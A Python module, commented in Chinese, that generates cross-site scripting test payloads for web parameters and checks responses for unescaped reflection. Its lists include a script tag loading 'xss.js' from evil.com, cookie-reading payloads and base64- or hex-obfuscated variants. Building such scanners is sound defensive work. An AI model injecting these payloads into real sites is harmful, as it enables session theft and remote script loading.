"""
XSS 专项检测模块
对字符串类型参数进行 XSS 专项测试，覆盖常用 XSS 模式
"""

from typing import Dict, List, Any, Optional
from dataclasses import dataclass


@dataclass
class XSSTestCase:
    """XSS 测试用例"""
    param_name: str
    payload: str
    description: str
    severity: str = "high"  # high, medium, low


class XSSTestStrategy:
    """XSS 专项测试策略"""

    # 经典 script 标签类
    SCRIPT_PATTERNS = [
        ("<script>alert('XSS')</script>", "经典 script 弹窗"),
        ("<script>alert(document.cookie)</script>", "窃取 cookie"),
        ("<script>alert('XSS')</script>", "重复 script 标签"),
        ("<script>alert(1)</script>", "数字 alert"),
        ("<script>confirm('XSS')</script>", "确认框"),
        ("<script>prompt('XSS')</script>", "输入框"),
        ("<script src='http://evil.com/xss.js'></script>", "外部脚本"),
        ("<script>eval('alert(1)')</script>", "eval 执行"),
        ("<script>document.write('<img src=x>')</script>", "document.write 写入"),
    ]

    # img 标签类
    IMG_PATTERNS = [
        ("<img src=x onerror=alert('XSS')>", "img onerror 弹窗"),
        ("<img src=x onerror=alert(document.cookie)>", "img 窃取 cookie"),
        ("<img src=x onerror=alert(1)>", "img 数字弹窗"),
        ("<img src=x onerror=confirm('XSS')>", "img 确认框"),
        ("<img src=x onerror=prompt('XSS')>", "img 输入框"),
        ("<img src=x onload=alert('XSS')>", "img onload 弹窗"),
        ("<img src=x onerror=eval(atob('YWxlcnQoMSk='))>", "base64 编码 payload"),
        ("<img src='x' onerror='alert(1)'>", "单引号属性"),
    ]

    # a 标签类（钓鱼/跳转）
    A_PATTERNS = [
        ("<a href='javascript:alert(1)'>点击</a>", "javascript: 协议"),
        ("<a href='http://evil.com'>钓鱼链接</a>", "钓鱼链接"),
        ("<a onclick=alert('XSS')>点击</a>", "onclick 事件"),
        ("<a onmouseover=alert('XSS')>悬停</a>", "onmouseover 事件"),
        ("<a href='#' onclick='alert(document.cookie)'>点击</a>", "onclick 窃取 cookie"),
    ]

    # iframe 类
    IFRAME_PATTERNS = [
        ("<iframe src='javascript:alert(1)'>", "iframe javascript 协议"),
        ("<iframe src='http://evil.com'>", "iframe 外部页面"),
        ("<iframe onload=alert('XSS')>", "iframe onload 弹窗"),
        ("<iframe src='data:text/html,<script>alert(1)</script>'>", "data URI 注入"),
        ("<iframe src='data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=='>", "base64 iframe"),
    ]

    # SVG 类
    SVG_PATTERNS = [
        ("<svg onload=alert('XSS')>", "svg onload 弹窗"),
        ("<svg><script>alert('XSS')</script></svg>", "svg script 标签"),
        ("<svg onerror=alert(1)>", "svg onerror 弹窗"),
        ("<svg><img src=x onerror=alert(1)></svg>", "svg 内嵌 img"),
        ("<svg><a href='javascript:alert(1)'>点击</a></svg>", "svg 内嵌 a"),
        ("<svg><iframe src='javascript:alert(1)'>", "svg 内嵌 iframe"),
    ]

    # body 标签类
    BODY_PATTERNS = [
        ("<body onload=alert('XSS')>", "body onload 弹窗"),
        ("<body onerror=alert(1)>", "body onerror 弹窗"),
        ("<body onmouseover=alert('XSS')>", "body onmouseover"),
        ("<body background='javascript:alert(1)'>", "body background"),
    ]

    # input 标签类
    INPUT_PATTERNS = [
        ("<input onfocus=alert('XSS') autofocus>", "input onfocus 自动聚焦"),
        ("<input onblur=alert('XSS') autofocus>", "input onblur 弹窗"),
        ("<input onerror=alert(1)>", "input onerror 弹窗"),
        ("<input type='text' onfocus=alert('XSS')>", "input text onfocus"),
        ("<input type='image' src=x onerror=alert(1)>", "input type=image"),
    ]

    # link 标签类（ stylesheet）
    LINK_PATTERNS = [
        ("<link rel='stylesheet' href='javascript:alert(1)'>", "link javascript"),
        ("<link rel='import' href='http://evil.com'>", "link import"),
        ("<style>@import 'javascript:alert(1)'</style>", "style @import"),
        ("<style>body{background:url('javascript:alert(1)')}</style>", "style background"),
    ]

    # div/span 类
    DIV_SPAN_PATTERNS = [
        ("<div onerror=alert(1)>", "div onerror 弹窗"),
        ("<div onmouseover=alert('XSS')>", "div onmouseover 弹窗"),
        ("<span onerror=alert(1)>", "span onerror 弹窗"),
        ("<span onmouseover=alert('XSS')>", "span onmouseover 弹窗"),
    ]

    # 编码变体类
    ENCODING_PATTERNS = [
        ("<script>alert&#40;1&#41;</script>", "HTML 实体编码括号"),
        ("<script>alert&#x28;1&#x29;</script>", "HTML 实体编码十六进制"),
        ("<img src=x onerror=alert&#40;1&#41;>", "img 实体编码"),
        ("<svg onload=alert&#40;1&#41;>", "svg 实体编码"),
        ("<script>\\u003cscript\\u003ealert(1)\\u003c/script\\u003e", "Unicode 转义"),
        ("<script>alert(String.fromCharCode(88,83,83))</script>", "String.fromCharCode 编码"),
        ("<script>eval('\\x61\\x6c\\x65\\x72\\x74\\x28\\x31\\x29')</script>", "十六进制 eval"),
        ("%3Cscript%3Ealert%281%29%3C%2Fscript%3E", "URL 编码 script"),
        ("<img src=x onerror=alert(String.fromCharCode(88,83,83))>", "img String.fromCharCode"),
        ("<script>alert('XSS')<!--", "HTML 注释变体"),
    ]

    ALL_PATTERNS = (
        SCRIPT_PATTERNS +
        IMG_PATTERNS +
        A_PATTERNS +
        IFRAME_PATTERNS +
        SVG_PATTERNS +
        BODY_PATTERNS +
        INPUT_PATTERNS +
        LINK_PATTERNS +
        DIV_SPAN_PATTERNS +
        ENCODING_PATTERNS
    )

    # 严重性映射
    SEVERITY_MAP = {
        "cookie": "high",
        "script src=": "high",
        "eval": "medium",
        "onerror": "high",
        "onload": "high",
        "onfocus": "medium",
        "onblur": "medium",
        "onmouseover": "medium",
        "onclick": "medium",
        "javascript:": "high",
        "外部脚本": "high",
        "钓鱼": "high",
        "iframe": "medium",
        "svg": "medium",
    }

    def generate(self, param_name: str, param_type: str = "string") -> List[XSSTestCase]:
        """
        生成 XSS 测试用例

        Args:
            param_name: 参数名称
            param_type: 参数类型（仅 string/str 类型产生 XSS 用例）

        Returns:
            XSS 测试用例列表
        """
        if param_type.lower() not in ('string', 'str'):
            return []

        test_cases = []
        for payload, description in self.ALL_PATTERNS:
            severity = self._determine_severity(description)
            test_cases.append(XSSTestCase(
                param_name=param_name,
                payload=payload,
                description=description,
                severity=severity
            ))
        return test_cases

    def generate_by_category(self, param_name: str, category: str) -> List[XSSTestCase]:
        """
        按类别生成 XSS 测试用例

        Args:
            param_name: 参数名称
            category: 类别（script/img/a/iframe/svg/body/input/link/div_span/encoding/all）

        Returns:
            XSS 测试用例列表
        """
        category_map = {
            "script": self.SCRIPT_PATTERNS,
            "img": self.IMG_PATTERNS,
            "a": self.A_PATTERNS,
            "iframe": self.IFRAME_PATTERNS,
            "svg": self.SVG_PATTERNS,
            "body": self.BODY_PATTERNS,
            "input": self.INPUT_PATTERNS,
            "link": self.LINK_PATTERNS,
            "div_span": self.DIV_SPAN_PATTERNS,
            "encoding": self.ENCODING_PATTERNS,
        }

        if category == "all":
            patterns = self.ALL_PATTERNS
        else:
            patterns = category_map.get(category, [])

        return [
            XSSTestCase(
                param_name=param_name,
                payload=payload,
                description=description,
                severity=self._determine_severity(description)
            )
            for payload, description in patterns
        ]

    def generate_high_severity_only(self, param_name: str) -> List[XSSTestCase]:
        """
        仅生成高危 XSS 测试用例（用于快速扫描）

        Args:
            param_name: 参数名称

        Returns:
            高危 XSS 测试用例列表
        """
        high_severity_patterns = [
            ("<script>alert('XSS')</script>", "经典 script 弹窗"),
            ("<script>alert(document.cookie)</script>", "窃取 cookie"),
            ("<script src='http://evil.com/xss.js'></script>", "外部脚本"),
            ("<img src=x onerror=alert('XSS')>", "img onerror 弹窗"),
            ("<img src=x onerror=alert(document.cookie)>", "img 窃取 cookie"),
            ("<a href='javascript:alert(1)'>点击</a>", "javascript: 协议"),
            ("<a href='http://evil.com'>钓鱼链接</a>", "钓鱼链接"),
            ("<iframe src='javascript:alert(1)'>", "iframe javascript 协议"),
            ("<iframe src='http://evil.com'>", "iframe 外部页面"),
            ("<svg onload=alert('XSS')>", "svg onload 弹窗"),
            ("<body onload=alert('XSS')>", "body onload 弹窗"),
            ("<script>eval('alert(1)')</script>", "eval 执行"),
        ]
        return [
            XSSTestCase(
                param_name=param_name,
                payload=payload,
                description=description,
                severity="high"
            )
            for payload, description in high_severity_patterns
        ]

    def _determine_severity(self, description: str) -> str:
        """根据描述确定漏洞严重性"""
        for key, severity in self.SEVERITY_MAP.items():
            if key in description:
                return severity
        return "medium"

    def get_all_payloads(self) -> List[str]:
        """获取所有 XSS payload（用于恶意请求检测）"""
        return [payload for payload, _ in self.ALL_PATTERNS]

    def get_payload_count(self) -> int:
        """获取总 payload 数量"""
        return len(self.ALL_PATTERNS)

    def check_html_response(self, response_body: str, payload: str) -> bool:
        """
        检查 HTML 响应是否包含未转义的 XSS payload

        Args:
            response_body: 响应体内容
            payload: 测试用的 payload

        Returns:
            True 如果 payload 未转义直接出现在响应中
        """
        if not response_body:
            return False

        # 移除常见编码后检查
        import html
        unescaped_payload = html.unescape(payload)

        # 检查 payload 是否直接存在于响应中（未转义）
        return payload in response_body or unescaped_payload in response_body

    def detect_stored_xss(self, response_body: str, payloads: List[str]) -> List[str]:
        """
        检测存储型 XSS（响应中反射的 payload）

        Args:
            response_body: 响应体内容
            payloads: payload 列表

        Returns:
            被反射的 payload 列表
        """
        reflected = []
        for payload in payloads:
            if self.check_html_response(response_body, payload):
                reflected.append(payload)
        return reflected